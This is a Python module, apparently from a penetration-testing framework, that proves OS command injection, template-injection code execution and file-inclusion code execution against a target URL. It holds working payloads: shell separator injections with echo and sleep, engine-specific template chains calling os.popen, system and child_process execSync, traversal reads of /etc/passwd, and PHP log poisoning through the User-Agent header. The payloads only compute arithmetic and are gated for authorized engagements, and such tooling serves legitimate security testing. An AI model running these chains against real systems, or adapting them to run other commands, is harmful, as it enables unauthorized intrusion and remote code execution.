"""Command execution — prove the shell, don't just suspect the injection.

Reflection is the default failure mode of naive command-injection checks: the
payload comes back in the body and a scanner counts that as RCE. The proofs
here are all *computed* by the target:

  * output-based: the injected shell evaluates `$((a*b))` and echoes the
    product; the request contains the operands, never the product, so a
    reflected payload cannot satisfy the oracle;
  * time-based blind: a `sleep` payload must cost seconds over its own control
    on two independent probes;
  * SSTI→RCE: an engine-specific chain runs `echo $((a*b))` and the page must
    return the product;
  * LFI→RCE: a PHP payload is written into a log through the User-Agent and
    included through the file parameter; the product only appears when the
    include *executes* the code.

Every action is HIGH risk and therefore ceiling-gated: it runs only when the
operator has raised `--max-risk` to HIGH for an authorized engagement.
"""

import re
import secrets
import time

from actions.registry import action, ActionContext, ActionResult
from actions.web.http_util import (body as _body, dedupe_param,
                                   session_headers, status as _status)
from tools.wrappers import curl


def _challenge() -> tuple:
    """Two operands and their product, sized so the product is collision-free."""
    a = secrets.randbelow(80) + 11
    b = secrets.randbelow(80) + 11
    return a, b, a * b


def _computed(body: str, expected: int, a: int, b: int) -> bool:
    """The target computed `a*b`; the response is not an echo of the request."""
    text = str(body or "")
    return str(expected) in text and f"{a}*{b}" not in text


def _shell_payloads(a: int, b: int) -> list:
    expr = f"$(({a}*{b}))"
    return [
        ("semicolon", f"; echo {expr}"),
        ("pipe", f"| echo {expr}"),
        ("and", f"&& echo {expr}"),
        ("or", f"|| echo {expr}"),
        ("subshell", f"$(echo {expr})"),
        ("backtick", f"`echo {expr}`"),
        ("newline", f"\necho {expr}"),
        ("brace", f";echo {expr};"),
        ("win-amp", f"& set /a {a}*{b}"),
        ("win-pipe", f"| set /a {a}*{b}"),
    ]


def _time_payloads(seconds: float) -> list:
    delay = f"{seconds:g}"
    return [
        ("linux-semicolon", f"; sleep {delay}"),
        ("linux-pipe", f"| sleep {delay}"),
        ("linux-subshell", f"$(sleep {delay})"),
        ("linux-backtick", f"`sleep {delay}`"),
        ("win-amp", f"& ping -n {int(seconds) + 1} 127.0.0.1"),
        ("win-pipe", f"| ping -n {int(seconds) + 1} 127.0.0.1"),
    ]


async def _timed(url: str, param: str, value: str, method: str,
                 headers: dict, timeout: int = 15,
                 identity: str | None = None) -> tuple:
    start = time.monotonic()
    kwargs = {"method": method, "headers": headers, "output": "full",
              "follow_redirects": False, "timeout": timeout}
    if identity:
        kwargs["identity"] = identity
    raw = await curl(dedupe_param(url, param, value), **kwargs)
    return time.monotonic() - start, raw


async def probe_cmd_injection(fetch, *, sleep_seconds: float = 6,
                              time_based: bool = True) -> dict:
    """Run the command-injection oracles over a caller-supplied fetcher.

    `fetch(value, timeout=15)` must return ``(elapsed_seconds, raw)`` where
    `raw` is the `curl` result dict. The action and the stage module share
    this function so a query parameter, a path placeholder and a JSON body
    are judged by exactly the same proof rules.

    Output-based proof: the target computes an arithmetic challenge and the
    product appears without the operands. Time-based proof: a sleep payload
    costs at least 60% of its own delay over a control, twice.
    """
    _elapsed, baseline = await fetch("bhs-baseline", timeout=15)
    if not baseline.get("status"):
        return {"confirmed": False, "confidence": "TENTATIVE",
                "error": "baseline request failed; injection not tested"}

    a, b, expected = _challenge()
    baseline_body = _body(baseline)
    for label, payload in _shell_payloads(a, b):
        _elapsed, raw = await fetch(payload, timeout=15)
        if str(expected) in baseline_body:
            continue
        if _computed(_body(raw), expected, a, b):
            _elapsed2, again = await fetch(payload, timeout=15)
            if not _computed(_body(again), expected, a, b):
                continue
            return {
                "confirmed": True,
                "confidence": "CONFIRMED",
                "data": {"technique": "output", "separator": label,
                         "payload": payload, "computed": expected,
                         "status": _status(raw)},
                "evidence": {
                    "action": "web.cmd_injection",
                    "technique": "output-based",
                    "separator": label,
                    "proof": f"shell computed {a}*{b}={expected}",
                },
            }

    if time_based:
        seconds = float(sleep_seconds or 6)
        threshold = max(0.02, seconds * 0.6)
        control, _ = await fetch("bhs-sleep-control",
                                 timeout=int(seconds) + 15)
        for label, payload in _time_payloads(seconds):
            first, _raw = await fetch(payload, timeout=int(seconds) + 15)
            if first - control < threshold:
                continue
            second, _raw2 = await fetch(payload, timeout=int(seconds) + 15)
            if second - control < threshold:
                continue
            return {
                "confirmed": True,
                "confidence": "CONFIRMED",
                "data": {"technique": "time", "separator": label,
                         "payload": payload,
                         "control_seconds": round(control, 2),
                         "probe_seconds": [round(first, 2),
                                           round(second, 2)]},
                "evidence": {
                    "action": "web.cmd_injection",
                    "technique": "time-based blind",
                    "delay_seconds": round(min(first, second) - control, 2),
                },
            }

    return {"confirmed": False, "confidence": "TENTATIVE",
            "error": ("no command execution confirmed (output and timing "
                      "oracles both negative)")}


@action(
    id="web.cmd_injection",
    risk="HIGH",
    detectability="high",
    requires=["url", "param"],
    produces="VulnCandidate",
    idempotent=True,
    timeout=180,
    description=(
        "Prove OS command injection: the target must compute and echo an "
        "arithmetic challenge (output-based), or a sleep payload must cost "
        "seconds over its control on two probes (time-based blind)."
    ),
    category="web",
)
async def cmd_injection(ctx: ActionContext) -> ActionResult:
    url = str(ctx.params.get("url") or ctx.target or "").strip()
    param = str(ctx.params.get("param") or "").strip()
    if not url or not param:
        return ActionResult(False, error="url and param are required")
    method = str(ctx.params.get("method") or "GET").upper()
    headers = session_headers(ctx)
    identity = str(ctx.params.get("identity") or "").strip() or None
    time_based = ctx.params.get("time_based", True) is not False
    sleep_seconds = float(ctx.params.get("sleep_seconds") or 6)

    async def fetch(value: str, timeout: int = 15):
        start = time.monotonic()
        kwargs = {"method": method, "headers": headers, "output": "full",
                  "follow_redirects": False, "timeout": timeout}
        if identity:
            kwargs["identity"] = identity
        raw = await curl(dedupe_param(url, param, value), **kwargs)
        return time.monotonic() - start, raw

    outcome = await probe_cmd_injection(
        fetch, sleep_seconds=sleep_seconds, time_based=time_based)
    if not outcome.get("confirmed"):
        return ActionResult(False, confidence=outcome.get("confidence",
                                                         "TENTATIVE"),
                            error=outcome.get("error"))
    return ActionResult(
        True, confidence=outcome["confidence"],
        data={"url": url, "param": param, **outcome["data"]},
        evidence=outcome["evidence"],
    )


# ── SSTI → code execution ────────────────────────────────────────────────

_SSTI_RCE = (
    ("jinja2-cycler",
     "{{ cycler.__init__.__globals__.os.popen('echo $(({a}*{b}))').read() }}"),
    ("jinja2-lipsum",
     "{{ lipsum.__globals__['os'].popen('echo $(({a}*{b}))').read() }}"),
    ("twig-filter",
     "{{ ['echo $(({a}*{b}))']|filter('system') }}"),
    ("twig-getfilter",
     "{{ _self.env.registerUndefinedFilterCallback('system') }}"
     "{{ _self.env.getFilter('echo $(({a}*{b}))') }}"),
    ("freemarker-execute",
     "<#assign ex='freemarker.template.utility.Execute'?new()>"
     "${ex('echo $(({a}*{b}))')}"),
    ("erb-backtick", "<%= `echo $(({a}*{b}))` %>"),
    ("smarty-system", "{system('echo $(({a}*{b}))')}"),
    ("pug-execsync",
     "= global.process.mainModule.require('child_process')"
     ".execSync('echo $(({a}*{b}))').toString()"),
    ("mako-popen",
     "${self.module.cache.util.os.popen('echo $(({a}*{b}))').read()}"),
)


async def probe_ssti_rce(fetch, *, baseline_value: str = "bhs-baseline") -> dict:
    """Prove template injection reaches code execution over `fetch`.

    `fetch(value, timeout=15)` returns ``(elapsed_seconds, raw_curl_dict)``.
    Each engine-specific chain runs `echo $((a*b))` through the template and
    must return the computed product without the operands; reflection is not
    execution.
    """
    _elapsed, baseline = await fetch(baseline_value, timeout=15)
    if not baseline.get("status"):
        return {"confirmed": False, "confidence": "TENTATIVE",
                "error": "baseline request failed"}

    a, b, expected = _challenge()
    for label, template in _SSTI_RCE:
        # Not str.format: several engine payloads legitimately contain braces.
        payload = template.replace("{a}", str(a)).replace("{b}", str(b))
        _elapsed, raw = await fetch(payload, timeout=15)
        if not _computed(_body(raw), expected, a, b):
            continue
        _elapsed, again = await fetch(payload, timeout=15)
        if not _computed(_body(again), expected, a, b):
            continue
        return {
            "confirmed": True, "confidence": "CONFIRMED",
            "data": {"engine": label, "computed": expected,
                     "status": _status(raw), "payload": payload},
            "evidence": {"action": "web.ssti.rce", "engine": label,
                         "proof": f"template ran echo {a}*{b}={expected}"},
        }

    return {"confirmed": False, "confidence": "TENTATIVE",
            "error": "no template engine executed the command payload"}


@action(
    id="web.ssti.rce",
    risk="HIGH",
    detectability="high",
    requires=["url", "param"],
    produces="VulnCandidate",
    idempotent=True,
    timeout=180,
    description=(
        "Escalate template injection to code execution: an engine-specific "
        "chain runs a shell arithmetic challenge and the page must return the "
        "computed product, not the payload."
    ),
    category="web",
)
async def ssti_rce(ctx: ActionContext) -> ActionResult:
    url = str(ctx.params.get("url") or ctx.target or "").strip()
    param = str(ctx.params.get("param") or "").strip()
    if not url or not param:
        return ActionResult(False, error="url and param are required")
    method = str(ctx.params.get("method") or "GET").upper()
    headers = session_headers(ctx)
    identity = str(ctx.params.get("identity") or "").strip() or None

    async def fetch(value: str, timeout: int = 15):
        start = time.monotonic()
        kwargs = {"method": method, "headers": headers, "output": "full",
                  "follow_redirects": False, "timeout": timeout}
        if identity:
            kwargs["identity"] = identity
        raw = await curl(dedupe_param(url, param, value), **kwargs)
        return time.monotonic() - start, raw

    outcome = await probe_ssti_rce(fetch)
    if not outcome.get("confirmed"):
        return ActionResult(False, confidence=outcome.get("confidence",
                                                         "TENTATIVE"),
                            error=outcome.get("error"))
    return ActionResult(
        True, confidence=outcome["confidence"],
        data={"url": url, "param": param, **outcome["data"]},
        evidence=outcome["evidence"],
    )


# ── LFI → code execution ─────────────────────────────────────────────────

_LOG_FILES = (
    "/var/log/apache2/access.log",
    "/var/log/apache/access.log",
    "/var/log/nginx/access.log",
    "/var/log/httpd/access_log",
    "/var/log/apache2/error.log",
    "/var/log/nginx/error.log",
    "/usr/local/apache/log/access_log",
    "/proc/self/environ",
)

_TRAVERSAL = "../" * 10
_PASSWD = "root:x:0:0:"


def _include(path: str) -> str:
    return _TRAVERSAL + path.lstrip("/")


def _passwd_seen(body: str) -> bool:
    """POSIX passwd evidence; macOS uses `root:*:0:0:` instead of `root:x:`."""
    return bool(re.search(r"root:[^:\r\n]*:0:0:", str(body or "")))


async def probe_lfi_rce(fetch, *, log_paths=None) -> dict:
    """Escalate confirmed file inclusion to PHP log-poisoning execution.

    `fetch(value, timeout=15, extra_headers=None)` returns
    ``(elapsed_seconds, raw_curl_dict)``. The parameter must first read
    `/etc/passwd`; the PHP payload is written into an access log via
    User-Agent, included through the same parameter, and the computed product
    must appear without raw `<?php` source.
    """
    paths = tuple(log_paths or _LOG_FILES)
    _elapsed, probe = await fetch(_include("/etc/passwd"), timeout=15)
    if not _passwd_seen(_body(probe)):
        return {
            "confirmed": False, "confidence": "TENTATIVE",
            "error": "file inclusion not confirmed; refusing to escalate blind",
        }

    a, b, expected = _challenge()
    php = f"<?php echo {a}*{b}; ?>"
    poison_headers = {"User-Agent": php}
    # Write the payload into the log first, on the same host and path.
    await fetch("", timeout=15, extra_headers=poison_headers)

    for log_path in paths:
        _elapsed, raw = await fetch(
            _include(log_path), timeout=15, extra_headers=poison_headers)
        text = _body(raw)
        if str(expected) not in text or "<?php" in text:
            # Either the include failed or the log line was echoed as text:
            # raw source is not execution.
            continue
        _elapsed, again = await fetch(
            _include(log_path), timeout=15, extra_headers=poison_headers)
        if str(expected) not in _body(again):
            continue
        return {
            "confirmed": True, "confidence": "CONFIRMED",
            "data": {"technique": "log-poisoning", "log": log_path,
                     "computed": expected, "status": _status(raw),
                     "payload": php},
            "evidence": {
                "action": "web.lfi.rce", "technique": "log poisoning",
                "log": log_path,
                "proof": f"included PHP computed {a}*{b}={expected}",
            },
        }

    return {
        "confirmed": False, "confidence": "TENTATIVE",
        "error": ("file inclusion confirmed, but no log line executed the "
                  "poisoned payload"),
    }


@action(
    id="web.lfi.rce",
    risk="HIGH",
    detectability="high",
    requires=["url", "param"],
    produces="VulnCandidate",
    idempotent=True,
    timeout=240,
    description=(
        "Escalate a confirmed file-inclusion parameter to code execution: "
        "write a PHP arithmetic payload into an access log via User-Agent, "
        "include the log, and require the computed product (raw source echoed "
        "back does not count)."
    ),
    category="web",
)
async def lfi_rce(ctx: ActionContext) -> ActionResult:
    url = str(ctx.params.get("url") or ctx.target or "").strip()
    param = str(ctx.params.get("param") or "").strip()
    if not url or not param:
        return ActionResult(False, error="url and param are required")
    method = str(ctx.params.get("method") or "GET").upper()
    headers = session_headers(ctx)
    identity = str(ctx.params.get("identity") or "").strip() or None
    log_paths = ctx.params.get("log_paths")
    if not isinstance(log_paths, (list, tuple)):
        log_paths = None

    async def fetch(value: str, timeout: int = 15, extra_headers=None):
        request_headers = dict(headers)
        if extra_headers:
            request_headers.update(extra_headers)
        start = time.monotonic()
        kwargs = {"method": method, "headers": request_headers,
                  "output": "full", "follow_redirects": False,
                  "timeout": timeout}
        if identity:
            kwargs["identity"] = identity
        raw = await curl(dedupe_param(url, param, value), **kwargs)
        return time.monotonic() - start, raw

    outcome = await probe_lfi_rce(fetch, log_paths=log_paths)
    if not outcome.get("confirmed"):
        return ActionResult(False, confidence=outcome.get("confidence",
                                                         "TENTATIVE"),
                            error=outcome.get("error"))
    return ActionResult(
        True, confidence=outcome["confidence"],
        data={"url": url, "param": param, **outcome["data"]},
        evidence=outcome["evidence"],
    )
